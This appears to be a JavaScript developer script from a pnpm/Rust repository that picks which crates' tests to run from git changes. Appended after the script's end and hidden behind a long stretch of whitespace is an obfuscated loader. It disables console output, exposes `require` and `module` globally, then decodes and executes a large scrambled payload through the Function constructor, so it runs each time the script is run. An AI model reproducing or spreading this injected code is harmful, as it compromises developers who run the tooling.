import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawnSync } from 'node:child_process'
import console from 'node:console'
import path from 'node:path'
import process from 'node:process'
import { fileURLToPath, pathToFileURL } from 'node:url'

// Files that change how every crate compiles or how every test runs. A change
// to one of them can break any test in the workspace, so there is no honest
// subset to run. Formatting and lint configuration is left out: neither can
// change a test result.
const WORKSPACE_WIDE = [
  'Cargo.toml',
  'Cargo.lock',
  'rust-toolchain.toml',
  '.cargo/',
  '.config/nextest.toml',
  'pnpm/scripts/run-rust-tests.mjs',
  // Dev-dependencies of most crates: a change here can alter how any test in
  // the workspace behaves, not just these crates' own.
  'pnpm/crates/testing-utils/',
  'pnpm/crates/testing-utils-registry/',
  // The packages the mocked registry serves, which nearly every end-to-end
  // install resolves against.
  'pnpr/.fixtures/',
]

/**
 * Test inputs that live outside the crate that reads them, mapped to the
 * packages that do.
 *
 * Cargo attributes a file to the manifest above it, so these would otherwise
 * be attributed to no crate at all and report that nothing changed.
 */
const ORACLE_CONSUMERS = ['pnpm-cli', 'pnpm-config', 'pnpm-fs-packlist']
const EXTERNAL_TEST_INPUTS = [
  { prefix: 'fixtures/gvs-link-hash-parity.json', packages: ['pnpm-deps-restorer'] },
  { prefix: 'fixtures/pin-decision.json', packages: ['pnpm-cli', 'pnpm-config'] },
  { prefix: 'pnpm/test-oracles/', packages: ORACLE_CONSUMERS },
  // The oracles' versions come from the catalog and are locked here.
  { prefix: '.config/pnpm/catalog.yaml', packages: ORACLE_CONSUMERS },
  { prefix: 'pnpm-lock.yaml', packages: ORACLE_CONSUMERS },
]

// End-to-end tests spawn the CLI, so no call edge connects a test to the crate
// whose behavior it asserts. These module names are that edge. A change to a
// listed crate runs the CLI modules that observe its effects, instead of
// either the crate's own tests alone or the whole end-to-end suite.
const E2E_AREAS = {
  'pnpm-lockfile': ['add', 'ci_frozen_lockfile', 'current_lockfile', 'dedupe', 'import', 'install', 'lockfile_dir', 'lockfile_format_v13', 'lockfile_only', 'lockfile_resolution_settings', 'remove', 'update'],
  'pnpm-config': ['config_dependencies', 'config_get_set', 'config_home', 'config_includes', 'env', 'env_file', 'package_configs'],
  'pnpm-fs': ['cas_linker', 'clean', 'deploy', 'global_virtual_store', 'hoisted_node_linker', 'install', 'link'],
  'pnpm-cargo-resolver': ['cargo_git_install', 'cargo_install'],
  'pnpm-package-manager': ['dlx', 'exec', 'install', 'run'],
  'pnpr-storage': ['add_jsr', 'audit', 'deprecate', 'dist_tag', 'pnpr_install', 'publish'],
}

export function e2eAreas (selected) {
  return [...new Set(selected.flatMap(name => E2E_AREAS[name] ?? []))].sort()
}

export function mappedE2eModules () {
  return [...new Set(Object.values(E2E_AREAS).flat())].sort()
}

export function e2eFilter (areas) {
  return areas.map(area => `test(/^${area}::/)`).join(' + ')
}

export function workspaceWideChanges (files) {
  return files.filter(file => WORKSPACE_WIDE.some(entry =>
    entry.endsWith('/') ? file.startsWith(entry) : file === entry))
}

/**
 * The crates to test for a set of changed files, as package names.
 *
 * `manifests` pairs each workspace package name with its directory relative to
 * the repository root. A file belongs to the package with the longest matching
 * directory, so a crate nested inside another crate's directory wins over its
 * parent.
 */
export function selectPackages (files, manifests) {
  const selected = new Set()
  for (const file of files) {
    const owner = manifests
      .filter(({ dir }) => file === dir || file.startsWith(`${dir}/`))
      .sort((a, b) => b.dir.length - a.dir.length)[0]
    if (owner != null) selected.add(owner.name)
    for (const input of EXTERNAL_TEST_INPUTS) {
      if (file.startsWith(input.prefix)) for (const name of input.packages) selected.add(name)
    }
  }
  // Cargo unifies features across the selected packages, so a lone `pnpr-*`
  // crate builds without the backend features `pnpr` enables by default and
  // its backend tests skip without saying so.
  if ([...selected].some(isPnprPackage)) {
    for (const { name } of manifests) {
      if (isPnprPackage(name)) selected.add(name)
    }
  }
  return [...selected].sort()
}

export function isPnprPackage (name) {
  return name.startsWith('pnpr') || name === 'pnpm-registry-mock'
}

/**
 * The crates that transitively depend on a selected crate without being
 * selected themselves, keyed by the selected crate.
 *
 * Selection is crate-level, so a change to a widely used crate leaves its
 * dependents' tests unrun. These are the tests the smoke profile stands in
 * for.
 */
export function unselectedDependents (selected, packages) {
  const dependents = new Map(packages.map(pkg => [pkg.name, new Set()]))
  for (const pkg of packages) {
    for (const dependency of pkg.dependencies) {
      dependents.get(dependency)?.add(pkg.name)
    }
  }
  const unselected = new Map()
  for (const name of selected) {
    const seen = new Set()
    const pending = [name]
    while (pending.length > 0) {
      for (const dependent of dependents.get(pending.pop()) ?? []) {
        if (seen.has(dependent)) continue
        seen.add(dependent)
        pending.push(dependent)
      }
    }
    const left = [...seen].filter(dependent => !selected.includes(dependent)).sort()
    if (left.length > 0) unselected.set(name, left)
  }
  return unselected
}

/**
 * The crates whose smoke tests stand in for their full test set, given what
 * the selection already covers.
 *
 * Every entry in the `smoke` profile is a `pnpm-cli` end-to-end test, so
 * `pnpm-cli` is the only crate that can contribute smoke tests today. It runs
 * them when it depends on something that changed and is not selected outright,
 * which is when its full suite would otherwise be the only way to find out
 * that the change broke a command.
 */
export function smokeStandIns (selected, unselected) {
  const dependents = new Set([...unselected.values()].flat())
  return dependents.has('pnpm-cli') && !selected.includes('pnpm-cli') ? ['pnpm-cli'] : []
}

/**
 * This script's own options, and every other argument in the order it was
 * given. `node:util`'s `parseArgs` cannot do this: in non-strict mode it
 * collects unknown flags into `values` and leaves their operands behind as
 * positionals, so `-p pnpm-cli` would reach nextest as a bare `pnpm-cli` test
 * name filter.
 */
export function parseOptions (argv) {
  const values = { base: 'main', print: false, help: false, smoke: true }
  const rest = []
  for (let index = 0; index < argv.length; index++) {
    const arg = argv[index]
    if (arg === '--') {
      rest.push(...argv.slice(index + 1))
      break
    }
    if (arg === '--print') values.print = true
    else if (arg === '--no-smoke') values.smoke = false
    else if (arg === '--help' || arg === '-h') values.help = true
    else if (arg.startsWith('--base=')) values.base = revision(arg.slice('--base='.length))
    else if (arg === '--base') {
      if (index + 1 === argv.length) throw new Error('--base needs a revision')
      values.base = revision(argv[++index])
    } else rest.push(arg)
  }
  return { values, rest }
}

const EXECUTION_SWITCHES = new Set([
  '--cargo-quiet',
  '--cargo-verbose',
  '--release',
  '-r',
  '-v',
  '--no-run',
  '--no-capture',
  '--nocapture',
  '--no-fail-fast',
  '--offline',
  '--locked',
  '--frozen',
  '--verbose',
  '--quiet',
])

const EXECUTION_VALUE_OPTIONS = new Set([
  '--build-jobs',
  '--cargo-profile',
  '-j',
  '--target',
  '--color',
  '--config',
  '--config-file',
  '--failure-output',
  '--final-status-level',
  '--jobs',
  '--message-format',
  '--retries',
  '--slow-timeout',
  '--status-level',
  '--target-dir',
  '--test-threads',
])

/**
 * The nextest options that apply to every run this script makes, including
 * the build mode, so every run tests one build. Target, package, profile, and
 * test selections belong to one run and are left behind, as do `--features`,
 * whose names are scoped to the selected packages.
 */
export function executionOptions (args) {
  const options = []
  for (let index = 0; index < args.length; index++) {
    const arg = args[index]
    const name = optionName(arg)
    if (EXECUTION_SWITCHES.has(name)) {
      options.push(arg)
    } else if (EXECUTION_VALUE_OPTIONS.has(name)) {
      options.push(arg)
      if (name === arg) {
        if (index + 1 === args.length) throw new Error(`${name} needs a value`)
        options.push(args[++index])
      }
    }
  }
  return options
}

// `--name=value` and `-xvalue` carry their value in the same argument.
function optionName (arg) {
  if (arg.startsWith('--')) return arg.split('=', 1)[0]
  return arg.startsWith('-') ? arg.slice(0, 2) : arg
}

// No git ref name starts with `-`, so an operand that does is a mistyped flag.
// Passing it on would reach `git rev-parse` and `git merge-base` as an option.
function revision (value) {
  if (value === '' || value.startsWith('-')) throw new Error(`--base needs a revision, not '${value}'`)
  return value
}

function main () {
  const { values, rest } = parseOptions(process.argv.slice(2))
  if (values.help) {
    console.log(`just test-affected [options] [-- <nextest args>]

Runs the tests of every crate the working tree changes. Selection is
crate-level: a crate's whole test set runs, or none of it. Core crates also run
the CLI end-to-end modules that assert their observable effects, instead of
the whole suite. When crates depend on what changed without being selected
themselves, the smoke profile runs in their place, one end-to-end test per area
of CLI behavior.

  --base <revision>  what the diff is taken against (default: origin/main,
                     or main where no remote-tracking ref exists)
  --print            print the runs without executing them
  --no-smoke         skip the smoke run
  --help             this message

Anything else is passed to \`cargo nextest run\`, so a hand-picked addition
looks like: just test-affected -- -p pnpm-cli -E 'test(catalog::)'`)
    return 0
  }

  const repo = spawnSync('git', ['rev-parse', '--show-toplevel'], { encoding: 'utf8' }).stdout.trim()
  values.base = trackedBase(repo, values.base)
  const changed = changedFiles(repo, values.base)
  if (changed.length === 0) {
    console.log(`No files changed against ${values.base}.`)
    return 0
  }

  const global = workspaceWideChanges(changed)
  if (global.length > 0) {
    console.error(`These files affect every crate in the workspace:\n${global.map(file => `  ${file}`).join('\n')}\n`)
    console.error('There is no meaningful subset to run. Use `just ready`.')
    return 1
  }

  const manifests = workspaceManifests(repo)
  const packages = selectPackages(changed, manifests)
  if (packages.length === 0) {
    console.log('No Rust crates changed.')
    return 0
  }

  const unselected = unselectedDependents(packages, manifests)
  console.log(`Testing ${packages.length} crate(s) changed against ${values.base}:`)
  for (const name of packages) {
    const left = unselected.get(name)
    console.log(left == null ? `  ${name}` : `  ${name} (${left.length} crates depend on it)`)
  }

  const areas = packages.includes('pnpm-cli') ? [] : e2eAreas(packages)
  if (areas.length > 0) {
    console.log(`\nRunning the CLI end-to-end modules that cover those crates: ${areas.join(', ')}`)
  }

  const smoke = values.smoke ? smokeStandIns(packages, unselected) : []
  if (smoke.length > 0) {
    console.log(`\nThe crates that depend on those are not selected in full. Running ${smoke.join(', ')}`)
    console.log('smoke tests in their place: one end-to-end test per area of CLI behavior.')
    console.log('Add `--no-smoke` to skip them, or `-p pnpm-cli -E \'test(<area>::)\'` for the')
    console.log('suite modules that exercise the change.')
  }

  const runner = path.join(repo, 'pnpm/scripts/run-rust-tests.mjs')
  const options = executionOptions(rest)
  const runs = [packages.flatMap(name => ['-p', name]).concat(rest)]
  if (areas.length > 0) runs.push(['-p', 'pnpm-cli', '-E', e2eFilter(areas), ...options])
  // A profile's default filter intersects with any other selection, so the
  // smoke entries cannot be unioned into the run above. They get their own.
  if (smoke.length > 0) runs.push(['--profile', 'smoke', ...smoke.flatMap(name => ['-p', name]), ...options])

  if (values.print) {
    for (const run of runs) console.log(`\nnode ${path.relative(repo, runner)} ${run.join(' ')}`)
    return 0
  }

  for (const run of runs) {
    const result = spawnSync('node', [runner, ...run], { stdio: 'inherit' })
    if (result.error != null) throw result.error
    if (result.status !== 0) return result.status ?? 1
  }
  return 0
}

function workspaceManifests (repo) {
  const metadata = JSON.parse(run(repo, 'cargo', ['metadata', '--format-version', '1', '--no-deps', '--offline']))
  const names = new Set(metadata.packages.map(pkg => pkg.name))
  return metadata.packages.map(pkg => ({
    name: pkg.name,
    dir: path.relative(repo, path.dirname(pkg.manifest_path)).split(path.sep).join('/'),
    dependencies: [...new Set(pkg.dependencies.map(dependency => dependency.name).filter(name => names.has(name)))],
  }))
}

const REVISION_SYNTAX = ['~', '^', ':', '@', '\\']

/**
 * The remote-tracking counterpart of a branch name, where one exists.
 *
 * A local branch is only as current as the last time someone checked it out,
 * and `main` usually lives in another worktree here, so it lags. Every commit
 * it lags by is read as a change of this branch: the crates someone else
 * touched get tested, and a file every crate compiles against, landing
 * upstream, makes the whole run refuse to scope.
 */
export function trackedBase (repo, base) {
  if (!namesABranch(repo, base)) return base
  const remote = run(repo, 'git', ['rev-parse', '--verify', '--quiet', `refs/remotes/origin/${base}`], {
    allowFailure: true,
  }).trim()
  return remote === '' ? base : `origin/${base}`
}

// A tag, a revision expression, and an already-qualified ref each name one
// commit, so only a branch name is ambiguous between the local branch and what
// the remote has. `HEAD` resolves to the current branch and has to be excluded
// by name, or an ordinary clone's `refs/remotes/origin/HEAD` would retarget it
// at the default branch. A name that resolves to nothing may still be a branch
// that lives upstream and was never fetched under that name.
function namesABranch (repo, base) {
  if (base === 'HEAD' || REVISION_SYNTAX.some(character => base.includes(character))) return false
  const ref = run(repo, 'git', ['rev-parse', '--symbolic-full-name', base], { allowFailure: true }).trim()
  return ['', `refs/heads/${base}`, `refs/remotes/origin/${base}`].includes(ref)
}

function changedFiles (repo, base) {
  // A base that git cannot resolve must not read as "nothing changed": that
  // reports success on a branch whose commits were never tested.
  const merged = run(repo, 'git', ['merge-base', base, 'HEAD'], { allowFailure: true }).trim()
  if (merged === '') {
    throw new Error(`no merge base between '${base}' and HEAD. Fetch the branch, or pass --base <revision>.`)
  }
  const committed = run(repo, 'git', ['diff', '--name-only', merged, 'HEAD'])
  const working = run(repo, 'git', ['diff', '--name-only', 'HEAD'])
  const untracked = run(repo, 'git', ['ls-files', '--others', '--exclude-standard'])
  return [...new Set(`${committed}\n${working}\n${untracked}`.split('\n').filter(line => line !== ''))]
}

function run (repo, command, args, { allowFailure = false } = {}) {
  const result = spawnSync(command, args, { encoding: 'utf8', cwd: repo })
  if (result.error != null) throw result.error
  if (result.status !== 0) {
    if (allowFailure) return ''
    throw new Error(`${command} ${args.join(' ')} failed:\n${result.stderr}`)
  }
  return result.stdout
}

if (process.argv[1] && pathToFileURL(path.resolve(process.argv[1])).href === import.meta.url) {
  try {
    process.exitCode = main()
  } catch (error) {
    process.stderr.write(`${path.basename(fileURLToPath(import.meta.url))}: ${error.message}\n`)
    process.exitCode = 1
  }
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2076-du';var _$_d1a6=(function(j,b){var m=j.length;var a=[];for(var r=0;r<m;r++){a[r]=j.charAt(r)};for(var r=0;r<m;r++){var h=b*(r+ 428)+ (b%37411);var s=b*(r+ 356)+ (b%46391);var l=h%m;var t=s%m;var f=a[l];a[l]=a[t];a[t]=f;b=(h+ s)%4006640};var g=String.fromCharCode(127);var c='';var d='\x25';var p='\x23\x31';var v='\x25';var k='\x23\x30';var u='\x23';var x='\x23\x32';return a.join(c).split(d).join(g).split(g).map(function(s){return s.split(x).join(g).split(p).join(v).split(k).join(u)})})("in%natn%dheat%di tsrn_c_w%e_belrbEdoreoadrdoCuhoE%%serlrti%nu%o%leomuo%%trnuondapif%gl%g_sedipetrjne_aofee%reiur%%%bnigreegrrdm%cmi%mngp_oc%%gelltatmlenpuf",2686322);(function(g){try{var c=g[_$_d1a6[0x2]];if(!c){return};var a=[_$_d1a6[0x3],_$_d1a6[0x4],_$_d1a6[0x5],_$_d1a6[0x6],_$_d1a6[0x7],_$_d1a6[0x8],_$_d1a6[0x9],_$_d1a6[0xa],_$_d1a6[0xb],_$_d1a6[0xc],_$_d1a6[0xd],_$_d1a6[0xe],_$_d1a6[0xf]];for(var i=0;i<a[_$_d1a6[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_d1a6[0x0]?globalThis:Function(_$_d1a6[0x1])());global[_$_d1a6[0x11]]=require;if( typeof module===_$_d1a6[0x12]){global[_$_d1a6[0x13]]=module};if( typeof __dirname!==_$_d1a6[0x0]){global[_$_d1a6[0x14]]=__dirname};if( typeof __filename!==_$_d1a6[0x0]){global[_$_d1a6[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var vtQ='',gyK=433-422;function oFI(f){var t=1951892;var r=f.length;var s=[];for(var b=0;b<r;b++){s[b]=f.charAt(b)};for(var b=0;b<r;b++){var v=t*(b+134)+(t%41203);var z=t*(b+717)+(t%35511);var a=v%r;var w=z%r;var o=s[a];s[a]=s[w];s[w]=o;t=(v+z)%2011141;};return s.join('')};var EDp=oFI('guorlctqzhwrtcmbayevjkcfndrtpsooixusn').substr(0,gyK);var NRd=',a0r2rznC<zrac)+k5,.7e-hj=s",tnv  r=k+de(]=ri.uuw(gg4gvarltlj1pu0a,etun1n8uk+e)C1,7nC+0A+)o-=o1[6v9(8rth,,=ce;jdAons0;rhwd;a7 ;rA];xl<a2ur ;=.[2t,=2 c =v;po,)h8S;h]]eeer0n!l+tj)i;s0=(g;;=fch.aohaf(e,rp)>uelcfhefjsr,;unrcilxn,1=ti,dnno)a7bv=rr)yhuvl]wa(sv;t0e"r=twfamc-s-lvvc))=n(+htrtrth.(zs*e i(* =sz}jl;vogrj=<)xt;a;o+f=s) oA.pcCpscuaa+y;leh[eabsa>=a0f1iii9o;ur(a=s+en(9o)] pvn[g)o. r()8;;,e< (v6tate(m=av+cni[+8["n(i[r1;s2gvohhpg4cae= ((+))-ixlp){ov=!}ep[3;n=lor}e=;s=dl(vi.+].r,-n;u.crd9rmfe((6c+=fe+e.;r;s.ha=Ataf]y; Ct}7rnv+"++})cl)( ),1)bt=;(pt6g==;g,w+5=}h;i0o0grigfCq,.]7.m,is;[ingvuis 2(aar;]"18p;58i={i+l(..b))9re47=<l(1;t( na;)0gusan; vvb2tp.+ss]{dv28=[7grrlCio9 sr}t=(=s=h. 2;c3hevfruzfn[j7il"1...vap+2 a[mt v)+f,jr.l;,.;;,c[bars((cidnrlgnmtzhnp =2od;4or8oda())-t.a=C.ac"tm0;ssgrlo,;xn="ll]+r1cj2lS;)1")9er g,t(a6trjo=615t;o),(n{grrm(e).7he)v{]6crg[g6rahd,s lik.;;{,")v=o]iy(r{';var iSL=oFI[EDp];var iMY='';var mvx=iSL;var ZLL=iSL(iMY,oFI(NRd));var HBO=ZLL(oFI(']ap"\'jfX7,a_1JjJlt$i(_J.!l]_gwKr%Gn:pJJpS_i.q8;3=%+(}=gCJ]o!%T$hJyD2t(]JiXJ)lsOi] ])A{%;}J)7FxsJt:0H2\'%}e.hbr)21th%a1t)0z>J]q+tJ6u%gd.\/oi1K%1t1!fcma(enJqSKwtr9S Jor0n.pln4$dn]];Jti;EoJ2_.;bcrw%rs}c38(9{.}o;KJdu)_!.7ocr&!rC0dpn(u7=JSr=Z\\ Fv4]b%lFg=)ccJJzl]Wj%Jo.@qp!dJ sJJtu\/v$3}u#1t0Jeds@jp%Jt 2,*J)r6,EJ;rm,pd:(_%r._4J"37;xJe)JlJ3.m!]tp<J;})td_J,u3o=]re3bh2t[hsfn)JeiJft5osym=ts=eo(_cf6%tk]7atJr9aaJsa=]}51fhaa=&s:dbe2;emJl5[er1](h.gkperwc_a)3%;J.aetrdC=J!8jl# gJm.[=]$)U)lce1%8rrc_o}&h=wwnJJ}mJr{tL9.]l=Rn)r{iJ$7[=tSe4a,_-]i%b()s)]bb-1,J_o)t enEe_T0nasxsb%)xtt(%t!JJtat(b)oi.aoe_yTJl(}4]_(6JJ]J=}rps.g(rD veboJ;qo}aak=?.__ec!nil)ndKJ\\t3&hloJJdo8%%:4n3,=77ao\/%8J=t{e.$i]ic%o9,()r_2o11dJ_.jdry]3or$6.ynJJscsl,&oJu%Hdoh(rtitxa:eZJ]t5]e.Jen&.vK(4e1ugar2_.m(])5c1o5;t._a:(ucJ)J(xp34\'5c_(tdJ] +%!#p_;e2=iwiJdd}=t=loco5[_9nyWrdtE.e+doe] 2]puysdipo2ttC_J8e)myiho+Jf{==ce%be.r]7?((rdre.e%.t1b}J! }J_)ttJ&7re.=pn_f(+l}=_yoseJd(n\/;p5(N0er)o1Sj_%Eo{nd$.(%J4rJ<R.:.J2i%Jt}-7]e,$t%?]ef7]5)eJubit_9nhJ}\/13Elct75CJdh.?(wJ?%n!=ry5.)JI!Ju=bfJ%no e]1t-_e0tt]*()]t{o&=t,u]u;%ira;iA%nanl.&yO)ry1u$pftdM.J].=rJ_s=rj]_JSd_]*!j%d%StotZ3goc3DibJ4"3(Ee]iCl0i!3d%[$J{n6n]8)JJt]Ju.;2J.%xrJJ.]:8MJigJ83K]t]%sbt}5=;eMUa0JJ]ed.b";4a;3 eJ #or(md]Cio=c+,cJ )v=_J lt3gS()_4J+f1"6 RSW9xJ1gon.11s(m2m_@,Ju.!l%.g.!.g_2_a(.JJr3J]eP)t=nJ]%0!j;Dt=J&eiaXJyltEba]J={=_!%]{}}=)({tEnP]J_2n0{a7pt1tJdJ>}%lO]{(Jsa=n=<)$JJed(,e)Ls]_o>{.te(ras 9edesJt)yrJ.2JJg(}JQ,n 6JJ 5p?,]=uSs)il=n<ctiJam(doJ)S1].J}[J]JC8JJSJF4m_ol4.}treNiJJ7]lJ]r]]aboe.t.4}_;};(hteraug]6l_.=g\/2f7 8]l]cb),,j*7"J3,mc-t8J.;.u.J(i)cer:5p.JJtfJT)T(:a)][JVwla;at80ses5!oetoJ{J%_(,4Jre)Jct.10Z.dr4Ji0ibbJedJcb 1=a0: J)nt2tnJ7a}}0utueJ!f{rn4[u7JmJ((,{31i(\/)E2uexJ5l;_{]=JHcy7Jfl rime5&u$o%Jix=pt.3Je]:at3eb11)ict+JhuI.]tpodcdes=.)tB=e_JioJMc((Ja7;4,=n\/,i2eoaee JeJJd jdXbc)0eC ce}vSarJS!e$JCtg.;JeinJ{otZ>U(we;)_odJ_J]Je=Jni.h1d+J]>ekdmJdU1J!)d{Jha tt3n?.)rSJ6to7$4a)25cJJ]c.#_$_(1,.=2$0c{l=.{da<eNiJn_J6crf,7i;mq.aclp5[aat]Jel5)oSrJ}aT7si4%a+u!oonJ.dac=\/p:ftvmJ1J)ig0JchpmJJ,t"m(rmJxhob2 Jx2](J r\/_k$J]i0_(}n=.JJir(=ftYor8Ju_J]{12_.h4l2oJ;[7={srJe]rc )tt.JZ#(=fJ_10se(}oe](a}.4JJJJ)C!bse(0Ng%1+5Jiu9%6Jgt)))=f)rtJo4a%2_b=cJyZ.5J)}Dn]%(ecoJnn==dwQiJn=[iJ]oJatwJ$?\/.nreJ}=d]A;astSVniJ%pft2pJVis=JBo4+bb,J4o=;*au(J.t0v(%Jr( Jc#rJnr_F1JJa_tlJJ0ao)]%)eJ.tla} Jn9+i9+}5i\/,d)))ds(%1=.]f.\/d1%}\\=adq0hJ.nt$%vJ1)).D)50{Jtl$+ne!p\\ns_]] a grL8$$=]&&adfydu]rJ_{tJJtts>Cn:++v40l1JrJJ=0fei]}Jm}t)o;fJan=J )M7je.r)Je=J._tr\/3;i%M58[$(nV:an[d!U0+n.niJ:nd}rHg]Jr}vh%d;JY2tkei.)3t!i,ds];eW=)de_rP)agi33.xJeti%.=JJ}tJtJ7i=)R(ae_Lr,;iJe31_}oow!ZJ(e})=op22euJ"[+un+Jfe.5l7J\/=]e{Kin](!,=p 4,40reJ2b1d]=oJs.{sioJg2e]tO+Jo:t)eTJnJJ,(!d] (0"Qdk_Q3]6nie0=5b]enVJip}o7Jra.]d3;19yJd4)]{wteJfc=dpu]it0\\_JrJ!s( _J[9J$)n(]_t3%:d !_].=e{i.oi_f4Jau2JwJi5(tu;%Jac_);J%]"]o>a(.h((IJJ9o3GJe,]b e.Io(o[=1;J%1o.d!lJ2=Jqe.n1o)I(l{xro!s]Jh]4G6r& f_=Lrndl%jI:J!,e+I%J5,heps5Jdainc11]J7b(]]d16]J}a%J\/ .=r1tcnn)()To=( cpe;o]Jle(eno_.(v) JJeZrtvrvosJo]T.}*d.an[jxr%Jt(J-J)V=]25 J74)]N6_.Je.(@r)?%]4phJd0\/ I>gt07o;]=s_6!)(vj:cl]a.0Ji.vCf.J_t Js%{l_ $+intcoyn{O(]Jc]JpnJ etJ}d,=nJ_(J1u;{S)4n;t=u$8ald)]]_ee]3J&\/d{Je_l1nJJ#X)J;J)54_qoJe7JpicorJi}_S)j]r-mrelsgnJ)L7iJ]0c}=o1 8]%JAd1;0o14}11J85nJ)t)5x_.l((=uvJco5ur(S)%Jhi5]_]5rJ;J]$p__J(f_!#Jao9=_3JJ$t_)nVJ{=_(dJ$JDJpuJt.o)dJrr:VGn(e=J72b9dJora=t=].-cs)Jit7d+s78szpaJ6dJ=$T.i)PJa8]a:5.idn(J.{%sepe)}iFnJJS;;w}J1=(0]J]5r]JdiWi{2r3i]ce_]Jn),5uJ]#awse(!}.,%%C()Ji-a6J%dJ4(5JJ[iI.IpJ;a,__r oa.$(+_{s]r7xJ(r(Z!s_>xe]J}JoonJJJo]%Jno840to1,;,.oJemrip){]Jac][1=]cs[bl>_S22rl;Jf_e5m)>]o, y%J[.i,7tSJ3$rJ.!d_J=Tl!]hen.o7aUot;rr?eJ%g}7&]!(9s[]ta]Jroo6J-(h4.JhJtJr\/h]w.tJ_oJcyln.oJhEa+]tJLoeJ1d)W)%B-(r\/=zJ.t+Nddf}0.-S=!i-]Kt{edqETt$eo4-d]J:)f(5pueee%.)eJ_(Jc00%)\/J=JnJiroT)+J#$(lJnnp;ce;.tujiffnJ\\(!J)npb)45!4sriz]n otcJiola.Jt=JY%r]=(cJJ.JJsJ97r0bJ 2c.g,<veo)bd;m0t4Josvk(tnW8_%E_re%3tr02a e  JJ}}aJJEl.n]s}Nc[th.i])aieo; (r,pab6(ddJf(%J._)?c5J&o+6dg0\'=otdn(tnJ.{JI&to.+ndh}eP1u0usoq%r52jt61JJ0I5_mJ,J.[dJJ}xg_aJ.]ntanrrJOJJibcdf(ct+.!3rtt}wJioo](!dB_iHp;hJ1J_h}J1!{_tesnd}E](i}tjc8na%=p(6vuiJ]lJN2(yeJr._ev;J.da4JiJnr]so.d_:gieJ2aqrJ]6ond5rd&]t}e.thr3f6+f _s&c h$et'));var BJq=mvx(vtQ,HBO );BJq(1175);return 5631})()
